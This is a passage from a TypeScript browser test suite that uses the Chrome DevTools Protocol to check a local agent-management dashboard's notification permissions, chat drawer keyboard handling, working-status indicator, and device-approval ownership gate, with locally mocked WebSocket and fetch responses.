    // 3. Browser refused permission: no one-time hint, and Notifications popover clearly shows blocked state
    {
      const { cdp, targetId } = await openPage("about:blank");
      try {
        await installBoardAndNotifShim(cdp, "denied", "denied");
        await cdp.send("Page.navigate", { url: `http://127.0.0.1:${demoPort}/` });
        await cdp.waitFor(
          'document.getElementById("status")?.classList.contains("on") && window.__board !== undefined && (document.getElementById("line-select")?.options.length ?? 0) > 0',
        );
        await cdp.chooseLine("team-line");
        await waitLineSettled(cdp);
        await cdp.eval(pushBlockedSeat("api", "Blocked while permission denied"));
        await cdp.eval("new Promise((r) => requestAnimationFrame(() => requestAnimationFrame(r)))");
        assert.equal(
          await cdp.eval<boolean>('document.getElementById("desktop-notify-hint").hidden'),
          true,
          "hint must not show when browser already refused notifications",
        );

        await cdp.click("#notify-toggle-btn");
        await cdp.waitFor('!document.getElementById("notify-popover").hidden');
        await cdp.screenshot("pr1199-popover-denied");
        const deniedAudit = await cdp.eval<{
          noteText: string;
          desktopDisabled: boolean;
          desktopChecked: boolean;
          forYouDisabled: boolean;
          forYouChecked: boolean;
          overflow: boolean;
        }>(`(() => {
          const d = document.querySelector('#notify-popover input[data-notify-pref="desktop"]');
          const fy = document.querySelector('#notify-popover input[data-notify-pref="forYouDesktop"]');
          const note = document.querySelector('#notify-popover [data-perm-state="denied"]');
          return {
            noteText: note?.textContent ?? "",
            desktopDisabled: Boolean(d?.disabled),
            desktopChecked: Boolean(d?.checked),
            forYouDisabled: Boolean(fy?.disabled),
            forYouChecked: Boolean(fy?.checked),
            overflow: document.documentElement.scrollWidth > window.innerWidth + 1,
          };
        })()`);
        assert.match(deniedAudit.noteText, /blocked notifications/i);
        assert.match(deniedAudit.noteText, /site settings/i);
        assert.equal(deniedAudit.desktopDisabled, true);
        assert.equal(deniedAudit.desktopChecked, false);
        assert.equal(deniedAudit.forYouDisabled, true);
        assert.equal(deniedAudit.forYouChecked, false);
        assert.equal(deniedAudit.overflow, false);
        assert.deepEqual(cdp.pageErrors, []);
        assert.deepEqual(cdp.consoleErrors, []);
      } finally {
        await closePage(cdp, targetId);
      }
    }

    // 4. Live denial when ticking desktop checkbox in #notify-popover immediately reflects blocked state
    {
      const { cdp, targetId } = await openPage("about:blank");
      try {
        await installBoardAndNotifShim(cdp, "default", "denied");
        await cdp.send("Page.navigate", { url: `http://127.0.0.1:${demoPort}/` });
        await cdp.waitFor(
          'document.getElementById("status")?.classList.contains("on") && (document.getElementById("line-select")?.options.length ?? 0) > 0',
        );
        await cdp.click("#notify-toggle-btn");
        await cdp.waitFor('!document.getElementById("notify-popover").hidden');
        await cdp.click('#notify-popover input[data-notify-pref="desktop"]');
        await cdp.waitFor(
          "document.querySelector('#notify-popover [data-perm-state=\"denied\"]') !== null",
        );
        const liveDenied = await cdp.eval<{
          calls: number;
          desktopDisabled: boolean;
          desktopChecked: boolean;
        }>(`({
          calls: window.__notifReqCalls,
          desktopDisabled: Boolean(document.querySelector('#notify-popover input[data-notify-pref="desktop"]')?.disabled),
          desktopChecked: Boolean(document.querySelector('#notify-popover input[data-notify-pref="desktop"]')?.checked),
        })`);
        assert.deepEqual(liveDenied, {
          calls: 1,
          desktopDisabled: true,
          desktopChecked: false,
        });
        assert.deepEqual(cdp.pageErrors, []);
        assert.deepEqual(cdp.consoleErrors, []);
      } finally {
        await closePage(cdp, targetId);
      }
    }
  });

  it("shows #drawer-sent-list inside right-hand Chat pane (and falls back on no-transcript hosts) while supporting Enter-to-send, Shift+Enter newline, IME guard, @ popover priority, and receipt dismiss", async () => {
    const { cdp, targetId } = await openPage("about:blank");
    try {
      await cdp.load(`http://127.0.0.1:${demoPort}/`);
      await cdp.send("Emulation.setDeviceMetricsOverride", {
        width: 1440,
        height: 900,
        deviceScaleFactor: 2,
        mobile: false,
      });
      await cdp.waitFor(
        'document.getElementById("status")?.classList.contains("on") && (document.getElementById("line-select")?.options.length ?? 0) > 0',
      );
      await cdp.chooseLine("default");
      await cdp.waitFor("document.querySelector('#territory-graph [data-seat=\"beta\"]') !== null");
      await cdp.eval(`(() => {
        if (document.querySelector("#triage-dock .triage-stack") !== null) {
          document.querySelector("#triage-dock .triage-pill")?.click();
        }
      })()`);

      await cdp.clickReal('#territory-graph [data-seat="beta"]');
      await cdp.waitFor(
        '!document.getElementById("seat-drawer").hidden && (document.getElementById("drawer-seat-name")?.textContent ?? "").includes("beta")',
      );
      await cdp.waitFor(
        '!document.getElementById("drawer-tx-notice").hidden && (document.getElementById("drawer-tx-notice").textContent ?? "").includes("No transcript entries yet.")',
      );

      // 1. IME composing Enter & Shift+Enter must NOT send; @ popover Enter completes without sending
      await cdp.eval(`(() => {
        const ta = document.getElementById("drawer-compose-input");
        ta.focus();
        ta.value = "Draft line 1";
        ta.dispatchEvent(new Event("input", { bubbles: true }));
        ta.dispatchEvent(new KeyboardEvent("keydown", { key: "Enter", isComposing: true, bubbles: true, cancelable: true }));
        ta.dispatchEvent(new KeyboardEvent("keydown", { key: "Enter", shiftKey: true, bubbles: true, cancelable: true }));
      })()`);
      await new Promise((r) => setTimeout(r, 80));
      assert.equal(
        await cdp.eval<string>('document.getElementById("drawer-compose-input").value'),
        "Draft line 1",
        "IME composing Enter and Shift+Enter must not submit draft",
      );
      assert.equal(
        await cdp.eval<number>(
          'document.querySelectorAll("#drawer-sent-list .drawer-sent-row").length',
        ),
        0,
      );

      // Trigger @ mention popover -> Enter completes mention instead of sending
      await cdp.eval(`(() => {
        const ta = document.getElementById("drawer-compose-input");
        ta.value = "Check with @al";
        ta.setSelectionRange(ta.value.length, ta.value.length);
        ta.dispatchEvent(new Event("input", { bubbles: true }));
      })()`);
      await cdp.waitFor('!document.getElementById("drawer-ref-popover").hidden');
      await cdp.eval(`(() => {
        const ta = document.getElementById("drawer-compose-input");
        ta.dispatchEvent(new KeyboardEvent("keydown", { key: "Enter", bubbles: true, cancelable: true }));
      })()`);
      await cdp.waitFor('document.getElementById("drawer-ref-popover").hidden');
      const afterMention = await cdp.eval<string>(
        'document.getElementById("drawer-compose-input").value',
      );
      assert.ok(
        afterMention.includes("@alpha"),
        `Enter in @ popover must complete mention instead of sending: ${afterMention}`,
      );
      assert.equal(
        await cdp.eval<number>(
          'document.querySelectorAll("#drawer-sent-list .drawer-sent-row").length',
        ),
        0,
      );

      // 2. Plain Enter sends immediately; #drawer-sent-list lives inside #drawer-transcript-pane and hides empty notice
      await cdp.eval(`(() => {
        const ta = document.getElementById("drawer-compose-input");
        ta.dispatchEvent(new KeyboardEvent("keydown", { key: "Enter", bubbles: true, cancelable: true }));
      })()`);
      await cdp.waitFor(
        'document.getElementById("drawer-compose-input").value === "" && document.querySelectorAll("#drawer-sent-list .drawer-sent-row").length >= 1',
      );
      const chatSentAudit = await cdp.eval<{
        inTxPane: boolean;
        inComposer: boolean;
        sentHidden: boolean;
        noticeHidden: boolean;
        hasDismissBtn: boolean;
        text: string;
      }>(`(() => {
        const sent = document.getElementById("drawer-sent-list");
        const txPane = document.getElementById("drawer-transcript-pane");
        const composer = document.getElementById("drawer-composer");
        const notice = document.getElementById("drawer-tx-notice");
        return {
          inTxPane: sent.parentElement === txPane,
          inComposer: composer.contains(sent),
          sentHidden: sent.hidden,
          noticeHidden: notice.hidden,
          hasDismissBtn: sent.querySelector("button.drawer-sent-dismiss") !== null,
          text: sent.textContent ?? "",
        };
      })()`);
      assert.equal(
        chatSentAudit.inTxPane,
        true,
        "#drawer-sent-list must sit inside #drawer-transcript-pane",
      );
      assert.equal(
        chatSentAudit.inComposer,
        false,
        "#drawer-sent-list must not remain inside #drawer-composer",
      );
      assert.equal(chatSentAudit.sentHidden, false);
      assert.equal(
        chatSentAudit.noticeHidden,
        true,
        "empty transcript notice must hide once sent row appears",
      );
      assert.equal(
        chatSentAudit.hasDismissBtn,
        true,
        "receipt inside Chat pane keeps #1177 dismiss button",
      );
      assert.ok(chatSentAudit.text.includes("@alpha"), chatSentAudit.text);
      assert.ok(
        /Queued|Delivered|Turn ended|Answered/.test(chatSentAudit.text),
        `expected honest delivery badge, got: ${chatSentAudit.text}`,
      );

      await cdp.screenshot("drawer-sent-in-chat");

      // Tools filter hides sent rows & shows empty notice; All/Chat shows sent rows again
      await cdp.click('#drawer-tx-filters button[data-tx-filter="tools"]');
      await cdp.waitFor('document.getElementById("drawer-sent-list").hidden === true');
      assert.equal(
        await cdp.eval<boolean>('document.getElementById("drawer-tx-notice").hidden'),
        false,
      );
      await cdp.click('#drawer-tx-filters button[data-tx-filter="all"]');
      await cdp.waitFor('document.getElementById("drawer-sent-list").hidden === false');
      assert.equal(
        await cdp.eval<boolean>('document.getElementById("drawer-tx-notice").hidden'),
        true,
      );

      // Dismissing the receipt inside the right-hand Chat pane hides #drawer-sent-list and restores empty notice
      await cdp.click("#drawer-sent-list button.drawer-sent-dismiss");
      await cdp.waitFor(
        'document.getElementById("drawer-sent-list").hidden === true && document.getElementById("drawer-tx-notice").hidden === false',
      );

      // 3. No-transcript host (OpenCode) relocates #drawer-sent-list above #drawer-composer
      await cdp.click("#drawer-close");
      await cdp.waitFor('document.getElementById("seat-drawer").hidden');
      await cdp.click("#new-seat-btn");
      await cdp.waitFor(
        '!document.getElementById("seat-form-sheet").hidden && document.getElementById("sf-host") !== null',
      );
      await cdp.eval(`(() => {
        const hostSel = document.getElementById("sf-host");
        hostSel.value = "opencode";
        hostSel.dispatchEvent(new Event("change", { bubbles: true }));
      })()`);
      await cdp.waitFor('document.getElementById("sf-host").value === "opencode"');
      await cdp.eval(`(() => {
        const nameInp = document.getElementById("sf-name");
        nameInp.value = "oc-sent";
        nameInp.dispatchEvent(new Event("input", { bubbles: true }));
        const cwdInp = document.getElementById("sf-cwd");
        cwdInp.value = "/srv/batolin";
        cwdInp.dispatchEvent(new Event("input", { bubbles: true }));
      })()`);
      await cdp.click("#sf-preview-btn");
      await cdp.waitFor('document.getElementById("sf-confirm-add-btn") !== null');
      await cdp.click("#sf-confirm-add-btn");
      await cdp.waitFor(
        'document.getElementById("seat-form-sheet").hidden && document.getElementById("seat-drawer").classList.contains("is-no-transcript")',
      );

      await cdp.eval(`(() => {
        const ta = document.getElementById("drawer-compose-input");
        ta.value = "Ping headless seat";
        ta.dispatchEvent(new Event("input", { bubbles: true }));
        ta.dispatchEvent(new KeyboardEvent("keydown", { key: "Enter", bubbles: true, cancelable: true }));
      })()`);
      await cdp.waitFor(
        'document.getElementById("drawer-compose-input").value === "" && document.querySelectorAll("#drawer-sent-list .drawer-sent-row").length >= 1',
      );
      const noTxAudit = await cdp.eval<{
        inDrawerAboveComposer: boolean;
        visibleHeight: number;
        text: string;
      }>(`(() => {
        const drawer = document.getElementById("seat-drawer");
        const sent = document.getElementById("drawer-sent-list");
        const composer = document.getElementById("drawer-composer");
        const rect = sent.getBoundingClientRect();
        return {
          inDrawerAboveComposer: sent.parentElement === drawer && sent.nextElementSibling === composer,
          visibleHeight: Math.round(rect.height),
          text: sent.textContent ?? "",
        };
      })()`);
      assert.equal(noTxAudit.inDrawerAboveComposer, true);
      assert.ok(
        noTxAudit.visibleHeight >= 20,
        `sent list must be visibly rendered: ${noTxAudit.visibleHeight}`,
      );
      assert.ok(noTxAudit.text.includes("Ping headless seat"), noTxAudit.text);

      await cdp.screenshot("drawer-sent-no-tx-fallback");

      assert.deepEqual(cdp.pageErrors, [], `Page errors: ${cdp.pageErrors.join("; ")}`);
      assert.deepEqual(cdp.consoleErrors, [], `Console errors: ${cdp.consoleErrors.join("; ")}`);
    } finally {
      await closePage(cdp, targetId);
    }
  });

  it("shows the latest reply visibly while a working seat runs background tasks, folds it back when a new tool starts, and renders a non-interactive Working indicator when step-free", async () => {
    const { cdp, targetId } = await openPage("about:blank");
    try {
      const bgToolEntries: Array<Record<string, unknown>> = [
        {
          at: "2026-12-31T03:30:00Z",
          kind: "user",
          text: "Review the latest inbox batch and stay listening.",
        },
      ];
      for (let i = 0; i < 12; i++) {
        bgToolEntries.push(
          {
            at: `2026-12-31T03:30:${String(i * 2 + 1).padStart(2, "0")}Z`,
            kind: "tool_call",
            tool: "run_command",
            text: `check-item-${i + 1}`,
          },
          {
            at: `2026-12-31T03:30:${String(i * 2 + 2).padStart(2, "0")}Z`,
            kind: "tool_result",
            tool: "run_command",
            text: "ok",
          },
        );
      }
      bgToolEntries.push({
        at: "2026-12-31T03:30:40Z",
        kind: "assistant",
        text: "Finished checking all 12 items. Background inbox watcher remains active.",
      });

      const stepFreeEntries = [
        { at: "2026-12-31T03:35:00Z", kind: "user", text: "Status check?" },
        {
          at: "2026-12-31T03:35:02Z",
          kind: "assistant",
          text: "Ready and waiting on the background watcher.",
        },
      ];

      await cdp.send("Page.addScriptToEvaluateOnNewDocument", {
        source: `(() => {
          const modes = {
            bg_reply: ${JSON.stringify(bgToolEntries)},
            step_free: ${JSON.stringify(stepFreeEntries)},
          };
          window.__workingTxMode = "bg_reply";
          window.__pushWorkingTxEntry = null;
          const RealWS = window.WebSocket;
          window.WebSocket = class extends RealWS {
            send(frame) {
              try {
                const m = JSON.parse(frame);
                if (m.follow === "seat.transcript.follow" && m.params?.seat === "ui") {
                  const ws = this;
                  const subId = m.id;
                  const entries = modes[window.__workingTxMode] ?? [];
                  window.__pushWorkingTxEntry = (entry) => {
                    ws.dispatchEvent(new MessageEvent("message", {
                      data: JSON.stringify({ type: "event", id: subId, event: { event: "entry", entry } }),
                    }));
                  };
                  setTimeout(() => {
                    ws.dispatchEvent(new MessageEvent("message", {
                      data: JSON.stringify({ type: "following", id: subId, result: { line_breaks: true } }),
                    }));
                    for (const entry of entries) {
                      ws.dispatchEvent(new MessageEvent("message", {
                        data: JSON.stringify({ type: "event", id: subId, event: { event: "entry", entry } }),
                      }));
                    }
                    ws.dispatchEvent(new MessageEvent("message", {
                      data: JSON.stringify({ type: "event", id: subId, event: { event: "synced" } }),
                    }));
                  }, 15);
                  return;
                }
              } catch {}
              super.send(frame);
            }
          };
        })();`,
      });

      await cdp.load(`http://127.0.0.1:${demoPort}/`);
      await cdp.send("Emulation.setDeviceMetricsOverride", {
        width: 1440,
        height: 900,
        deviceScaleFactor: 2,
        mobile: false,
      });
      await cdp.waitFor(
        'document.getElementById("status")?.classList.contains("on") && (document.getElementById("line-select")?.options.length ?? 0) > 0',
      );
      await cdp.chooseLine("my-fleet");
      await cdp.waitFor("document.querySelector('#territory-graph [data-seat=\"ui\"]') !== null");

      // 1. Working seat with 12 tool calls + latest reply surfaces reply below collapsed Working fold
      await cdp.clickReal('#territory-graph [data-seat="ui"]');
      await cdp.waitFor('!document.getElementById("seat-drawer").hidden');
      await cdp.click("#drawer-tab-transcript");
      await cdp.waitFor(
        '(document.querySelector("#drawer-tx-list .tx-row.is-agent.is-final .tx-body")?.textContent ?? "").includes("Finished checking all 12 items")',
      );

      const bgAudit = await cdp.eval<{
        foldTag: string;
        foldOpen: boolean;
        foldLabel: string;
        hasLiveDot: boolean;
        finalVisible: boolean;
        finalText: string;
        hasCopyBtn: boolean;
      }>(`(() => {
        const list = document.getElementById("drawer-tx-list");
        const fold = list.querySelector(".tx-fold");
        const finalRow = list.querySelector(".tx-row.is-agent.is-final");
        const rect = finalRow?.getBoundingClientRect();
        return {
          foldTag: fold?.tagName.toLowerCase() ?? "",
          foldOpen: Boolean(fold?.open),
          foldLabel: fold?.querySelector(".tx-fold-lbl")?.textContent ?? "",
          hasLiveDot: fold?.querySelector(".tx-live-dot") !== null,
          finalVisible: Boolean(rect && rect.height > 16 && rect.width > 100),
          finalText: finalRow?.querySelector(".tx-body")?.textContent ?? "",
          hasCopyBtn: finalRow?.querySelector(".tx-copy-btn") !== null,
        };
      })()`);
      assert.equal(bgAudit.foldTag, "details");
      assert.equal(bgAudit.foldOpen, false);
      assert.equal(bgAudit.foldLabel, "Working · 12 tool calls");
      assert.equal(bgAudit.hasLiveDot, true);
      assert.equal(bgAudit.finalVisible, true);
      assert.ok(bgAudit.finalText.includes("Finished checking all 12 items"));
      assert.equal(bgAudit.hasCopyBtn, true);
      await cdp.screenshot("working-seat-latest-reply");

      // 2. Streaming a new tool_call folds the previous reply back into Working
      await cdp.eval(`window.__pushWorkingTxEntry({
        at: "2026-12-31T03:31:00Z",
        kind: "tool_call",
        tool: "run_command",
        text: "check-item-13",
      })`);
      await cdp.waitFor(
        'document.querySelector("#drawer-tx-list .tx-row.is-agent.is-final") === null && (document.querySelector("#drawer-tx-list .tx-fold-lbl")?.textContent ?? "").includes("13 tool calls")',
      );
      const midToolLabel = await cdp.eval<string>(
        'document.querySelector("#drawer-tx-list .tx-fold-lbl")?.textContent ?? ""',
      );
      assert.equal(midToolLabel, "Working · 1 message · 13 tool calls");

      // 3. Step-free working seat reply renders non-interactive div indicator + visible reply
      await cdp.click("#drawer-close");
      await cdp.waitFor('document.getElementById("seat-drawer").hidden');
      await cdp.eval('window.__workingTxMode = "step_free"');
      await cdp.clickReal('#territory-graph [data-seat="ui"]');
      await cdp.waitFor('!document.getElementById("seat-drawer").hidden');
      await cdp.click("#drawer-tab-transcript");
      await cdp.waitFor(
        '(document.querySelector("#drawer-tx-list .tx-row.is-agent.is-final .tx-body")?.textContent ?? "").includes("Ready and waiting")',
      );

      const stepFreeAudit = await cdp.eval<{
        detailsCount: number;
        indicatorTag: string;
        indicatorClass: string;
        label: string;
        hasLiveDot: boolean;
        beforeDisplay: string;
        finalText: string;
      }>(`(() => {
        const list = document.getElementById("drawer-tx-list");
        const ind = list.querySelector(".tx-fold");
        const sum = ind?.querySelector(".tx-fold-sum");
        return {
          detailsCount: list.querySelectorAll("details.tx-fold").length,
          indicatorTag: ind?.tagName.toLowerCase() ?? "",
          indicatorClass: ind?.className ?? "",
          label: ind?.querySelector(".tx-fold-lbl")?.textContent ?? "",
          hasLiveDot: ind?.querySelector(".tx-live-dot") !== null,
          beforeDisplay: sum ? getComputedStyle(sum, "::before").display : "",
          finalText: list.querySelector(".tx-row.is-agent.is-final .tx-body")?.textContent ?? "",
        };
      })()`);
      assert.equal(stepFreeAudit.detailsCount, 0);
      assert.equal(stepFreeAudit.indicatorTag, "div");
      assert.ok(stepFreeAudit.indicatorClass.includes("is-live"));
      assert.ok(stepFreeAudit.indicatorClass.includes("is-empty"));
      assert.equal(stepFreeAudit.label, "Working");
      assert.equal(stepFreeAudit.hasLiveDot, true);
      assert.equal(stepFreeAudit.beforeDisplay, "none");
      assert.ok(stepFreeAudit.finalText.includes("Ready and waiting"));
      await cdp.screenshot("working-seat-step-free-reply");

      assert.deepEqual(cdp.pageErrors, [], `Page errors: ${cdp.pageErrors.join("; ")}`);
      assert.deepEqual(cdp.consoleErrors, [], `Console errors: ${cdp.consoleErrors.join("; ")}`);
    } finally {
      await closePage(cdp, targetId);
    }
  });

  it("asks whose a new computer is before passphrase and approval, blocks approval without the first answer, shows somebody-else guidance, and skips the gate on rejoin (#1132)", async () => {
    const { cdp, targetId } = await openPage("about:blank");
    try {
      const SHA_NEW = "n".repeat(43);
      const SHA_REJOIN = "r".repeat(43);
      const PID_NEW = "newDeviceApproveProp01";
      const PID_REJOIN = "rejoinDeviceApproveP02";
      const nowIso = new Date().toISOString();
      const expSec = Math.floor(Date.now() / 1000) + 900;

      await cdp.send("Page.addScriptToEvaluateOnNewDocument", {
        source: `(() => {
          window.__rpcOps = [];
          const realFetch = window.fetch.bind(window);
          const joins = [
            {
              index: 101,
              device_name: "colleague-book",
              address: "192.168.1.88",
              created: ${JSON.stringify(nowIso)},
              rejoin: false,
            },
            {
              index: 102,
              device_name: "alice-mini",
              address: "192.168.1.89",
              created: ${JSON.stringify(nowIso)},
              rejoin: true,
            },
          ];
          const proposals = new Map();
          const RealWS = window.WebSocket;
          window.WebSocket = class extends RealWS {
            addEventListener(type, listener, opts) {
              if (type === "message" && typeof listener === "function") {
                const wrapped = (ev) => {
                  try {
                    const m = JSON.parse(String(ev.data));
                    if (m.type === "following" && m.result && m.result.inbox) {
                      m.result.inbox = {
                        ...m.result.inbox,
                        joins: [...joins],
                        proposals: [...proposals.values()].map((p) => ({
                          proposal_id: p.proposal_id,
                          kind: p.kind,
                          created: ${JSON.stringify(nowIso)},
                          expires_at: ${expSec} * 1000,
                          may_confirm: true,
                          title: p.page.title,
                        })),
                      };
                      listener.call(this, new MessageEvent("message", { data: JSON.stringify(m) }));
                      return;
                    }
                    if (m.type === "event" && m.event && m.event.type === "inbox") {
                      m.event = {
                        ...m.event,
                        joins: [...joins],
                        proposals: [...proposals.values()].map((p) => ({
                          proposal_id: p.proposal_id,
                          kind: p.kind,
                          created: ${JSON.stringify(nowIso)},
                          expires_at: ${expSec} * 1000,
                          may_confirm: true,
                          title: p.page.title,
                        })),
                      };
                      listener.call(this, new MessageEvent("message", { data: JSON.stringify(m) }));
                      return;
                    }
                  } catch {}
                  listener.call(this, ev);
                };
                return super.addEventListener(type, wrapped, opts);
              }
              return super.addEventListener(type, listener, opts);
            }
          };
          window.fetch = async (input, init) => {
            const url = typeof input === "string" ? input : input instanceof Request ? input.url : String(input);
            if ((url === "api" || url.endsWith("/api")) && init?.body) {
              try {
                const body = JSON.parse(String(init.body));
                window.__rpcOps.push({ op: body.op, params: body.params });
                const ok = (result) => new Response(JSON.stringify({ ok: true, result }), {
                  status: 200,
                  headers: { "content-type": "application/json" },
                });
                if (body.op === "joins.list") return ok([...joins]);
                if (body.op === "proposals.list") return ok([...proposals.values()].map((p) => ({
                  proposal_id: p.proposal_id,
                  kind: p.kind,
                  created: ${JSON.stringify(nowIso)},
                  expires_at: ${expSec} * 1000,
                  may_confirm: true,
                  title: p.page.title,
                })));
                if (body.op === "join.claim") {
                  const idx = Number(body.params?.index);
                  const j = joins.find((x) => x.index === idx);
                  if (j) {
                    const isRejoin = j.rejoin === true;
                    const pid = isRejoin ? ${JSON.stringify(PID_REJOIN)} : ${JSON.stringify(PID_NEW)};
                    proposals.set(pid, {
                      proposal_id: pid,
                      kind: "device.approve",
                      may_confirm: true,
                      target_here: null,
                      rejoin: isRejoin,
                      expires_at: ${expSec},
                      content_sha256: isRejoin ? ${JSON.stringify(SHA_REJOIN)} : ${JSON.stringify(SHA_NEW)},
                      page: isRejoin
                        ? {
                            title: 'Let the computer "alice-mini" of lan:alice join the hub again',
                            widens: [],
                            lines: [
                              "  a device of lan:alice joins again: the same device, its name, lines and confirm key kept",
                              "  check code: B4C9-7712 (refuse if the device is not at hand)",
                            ],
                          }
                        : {
                            title: 'Make the computer "colleague-book" one of yours',
                            widens: [],
                            lines: [
                              "  Once approved, it is a computer of yours: it can take part in every line of yours, give your sessions work and, with a passphrase of its own, change rules, invite people, and approve or revoke computers of yours. Approve only computers of your own.",
                              "  check code: F91A-30E8 (refuse if the device is not at hand)",
                            ],
                          },
                    });
                    return ok({ proposal_id: pid });
                  }
                }
                if (body.op === "proposal.show") {
                  const p = proposals.get(String(body.params?.proposal_id ?? ""));
                  if (p) return ok(p);
                }
                if (body.op === "proposal.confirm") {
                  proposals.delete(String(body.params?.proposal_id ?? ""));
                  return ok({ state: "confirmed" });
                }
                if (body.op === "proposal.reject") {
                  proposals.delete(String(body.params?.proposal_id ?? ""));
                  return ok({ state: "rejected" });
                }
              } catch {}
            }
            return realFetch(input, init);
          };
        })();`,
      });

      await cdp.load(`http://127.0.0.1:${demoPort}/`);
      await cdp.send("Emulation.setDeviceMetricsOverride", {
        width: 1440,
        height: 900,
        deviceScaleFactor: 2,
        mobile: false,
      });
      await cdp.waitFor(
        'document.getElementById("status")?.classList.contains("on") && (document.getElementById("line-select")?.options.length ?? 0) > 0',
      );
      await cdp.chooseLine("my-fleet");
      await cdp.waitFor('document.getElementById("needs-pill") !== null');
      await cdp.click("#needs-pill");
      await cdp.waitFor('document.querySelectorAll("#triage-dock [data-triage-join]").length >= 2');

      // 1. Open new computer join (#101) and claim it -> 3-choice ownership gate appears before passphrase
      await cdp.click('#triage-dock [data-triage-join="101"]');
      await cdp.waitFor('!document.getElementById("proposal-sheet").hidden');
      await cdp.click('#proposal-sheet [data-join-claim="1"]');
      await cdp.waitFor('document.getElementById("prop-owner-gate") !== null');

      const initialAudit = await cdp.eval<{
        labels: string[];
        checkedValues: string[];
        gateBeforePass: boolean;
        passHidden: boolean;
        passDisabled: boolean;
        confirmHidden: boolean;
        confirmDisabled: boolean;
        overflowX: number;
      }>(`(() => {
        const sheet = document.getElementById("proposal-sheet");
        const gate = document.getElementById("prop-owner-gate");
        const pass = document.getElementById("prop-passphrase");
        const confirmBtn = sheet.querySelector('[data-prop-confirm="1"]');
        const form = sheet.querySelector("form");
        const labels = Array.from(gate.querySelectorAll("label.prop-owner-opt")).map((l) => l.textContent.trim());
        const checkedValues = Array.from(gate.querySelectorAll('input[type="radio"]:checked')).map((i) => i.value);
        const children = Array.from(form.children);
        return {
          labels,
          checkedValues,
          gateBeforePass: children.indexOf(gate) >= 0 && children.indexOf(gate) < children.indexOf(pass),
          passHidden: Boolean(pass?.hidden),
          passDisabled: Boolean(pass?.disabled),
          confirmHidden: Boolean(confirmBtn?.hidden),
          confirmDisabled: Boolean(confirmBtn?.disabled),
          overflowX: sheet.scrollWidth - sheet.clientWidth,
        };
      })()`);
      assert.deepEqual(initialAudit.labels, [
        "The same, and it is mine",
        "It is somebody else's",
        "It is not the same, or I am not adding a computer",
      ]);
      assert.deepEqual(initialAudit.checkedValues, ["no"]);
      assert.equal(initialAudit.gateBeforePass, true);
      assert.equal(initialAudit.passHidden, true);
      assert.equal(initialAudit.passDisabled, true);
      assert.equal(initialAudit.confirmHidden, true);
      assert.equal(initialAudit.confirmDisabled, true);
      assert.ok(initialAudit.overflowX <= 1, `horizontal overflow: ${initialAudit.overflowX}`);
      await cdp.screenshot("device-approve-owner-default");

      // Dispatching submit on the form while option 3 is chosen cannot trigger proposal.confirm
      await cdp.eval(`(() => {
        const form = document.querySelector("#proposal-sheet form");
        form.dispatchEvent(new Event("submit", { bubbles: true, cancelable: true }));
      })()`);
      await new Promise((r) => setTimeout(r, 120));
      assert.equal(
        await cdp.eval<boolean>('window.__rpcOps.some((x) => x.op === "proposal.confirm")'),
        false,
        "approving must be unreachable while option 3 is selected",
      );

      // 2. Choose option 2 ("It is somebody else's") -> verbatim guidance shown, approving still unreachable
      await cdp.click('#prop-owner-gate input[data-owner-choice="theirs"]');
      await cdp.waitFor(
        '(document.getElementById("prop-owner-note")?.textContent ?? "").includes("batolin hub user add <name>")',
      );
      const theirsAudit = await cdp.eval<{
        noteText: string;
        passHidden: boolean;
        confirmHidden: boolean;
        confirmDisabled: boolean;
      }>(`(() => {
        const sheet = document.getElementById("proposal-sheet");
        const pass = document.getElementById("prop-passphrase");
        const confirmBtn = sheet.querySelector('[data-prop-confirm="1"]');
        return {
          noteText: document.getElementById("prop-owner-note")?.textContent ?? "",
          passHidden: Boolean(pass?.hidden),
          confirmHidden: Boolean(confirmBtn?.hidden),
          confirmDisabled: Boolean(confirmBtn?.disabled),
        };
      })()`);
      assert.ok(
        theirsAudit.noteText.includes(
          "Not approved. To let somebody else in, the hub's administrator (you, it may be) runs: batolin hub user add <name>, and gives them the pairing code",
        ),
        theirsAudit.noteText,
      );
      assert.equal(theirsAudit.passHidden, true);
      assert.equal(theirsAudit.confirmHidden, true);
      assert.equal(theirsAudit.confirmDisabled, true);
      await cdp.screenshot("device-approve-owner-theirs");

      await cdp.eval(`(() => {
        const form = document.querySelector("#proposal-sheet form");
        form.dispatchEvent(new Event("submit", { bubbles: true, cancelable: true }));
      })()`);
      await new Promise((r) => setTimeout(r, 120));
      assert.equal(
        await cdp.eval<boolean>('window.__rpcOps.some((x) => x.op === "proposal.confirm")'),
        false,
        "approving must be unreachable while option 2 is selected",
      );

      // 3. Choose option 1 ("The same, and it is mine") -> unlocks passphrase and Approve
      await cdp.click('#prop-owner-gate input[data-owner-choice="mine"]');
      await cdp.waitFor(
        '!document.getElementById("prop-passphrase").hidden && !document.querySelector(\'#proposal-sheet [data-prop-confirm="1"]\').disabled',
      );
      await cdp.screenshot("device-approve-owner-mine");
      await cdp.eval(`(() => {
        const inp = document.getElementById("prop-passphrase");
        inp.value = "my-local-passphrase";
        inp.dispatchEvent(new Event("input", { bubbles: true }));
      })()`);
      await cdp.click('#proposal-sheet [data-prop-confirm="1"]');
      await cdp.waitFor('document.getElementById("proposal-sheet").hidden');
      const confirmedOp = await cdp.eval<{ op: string; proposal_id: string; sha: string } | null>(
        `(() => {
          const hit = window.__rpcOps.find((x) => x.op === "proposal.confirm");
          return hit ? { op: hit.op, proposal_id: hit.params?.proposal_id ?? "", sha: hit.params?.content_sha256 ?? "" } : null;
        })()`,
      );
      assert.deepEqual(confirmedOp, {
        op: "proposal.confirm",
        proposal_id: PID_NEW,
        sha: SHA_NEW,
      });

      // 4. Open rejoining computer (#102, rejoin: true) -> NO 3-choice ownership gate, passphrase & Approve immediately visible
      await cdp.waitFor(
        "document.querySelector('#triage-dock [data-triage-join=\"102\"]') !== null",
      );
      await cdp.click('#triage-dock [data-triage-join="102"]');
      await cdp.waitFor('!document.getElementById("proposal-sheet").hidden');
      await cdp.click('#proposal-sheet [data-join-claim="1"]');
      await cdp.waitFor(
        '(document.getElementById("proposal-sheet")?.textContent ?? "").includes("B4C9-7712")',
      );
      const rejoinAudit = await cdp.eval<{
        hasOwnerGate: boolean;
        passHidden: boolean;
        confirmHidden: boolean;
        confirmDisabled: boolean;
      }>(`(() => {
        const sheet = document.getElementById("proposal-sheet");
        const pass = document.getElementById("prop-passphrase");
        const confirmBtn = sheet.querySelector('[data-prop-confirm="1"]');
        return {
          hasOwnerGate: document.getElementById("prop-owner-gate") !== null,
          passHidden: Boolean(pass?.hidden),
          confirmHidden: Boolean(confirmBtn?.hidden),
          confirmDisabled: Boolean(confirmBtn?.disabled),
        };
      })()`);
      assert.equal(
